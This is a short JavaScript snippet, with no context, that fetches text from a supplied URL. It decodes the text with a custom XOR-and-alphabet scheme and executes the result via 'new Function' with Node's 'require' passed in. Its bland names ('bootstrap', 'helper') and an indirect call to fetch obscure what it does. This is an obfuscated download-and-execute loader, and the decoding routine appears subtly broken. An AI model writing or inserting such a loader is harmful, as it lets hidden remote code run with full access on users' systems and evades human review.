function decode(input) {
  let result = '';
  for (let i = 0; i < input.length; i++) {
    const index = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=".indexOf(input[i]);
    result += String.fromCharCode(index ^ (i % 7));
  }
  return result;
}
const helper = {call: (fn, ...args) => fn(...args)};
async function bootstrap(url) {
  const response = await helper['call'](fetch, url);
  const program = decode(await response.text());
  (new Function("require", program))(require);
}
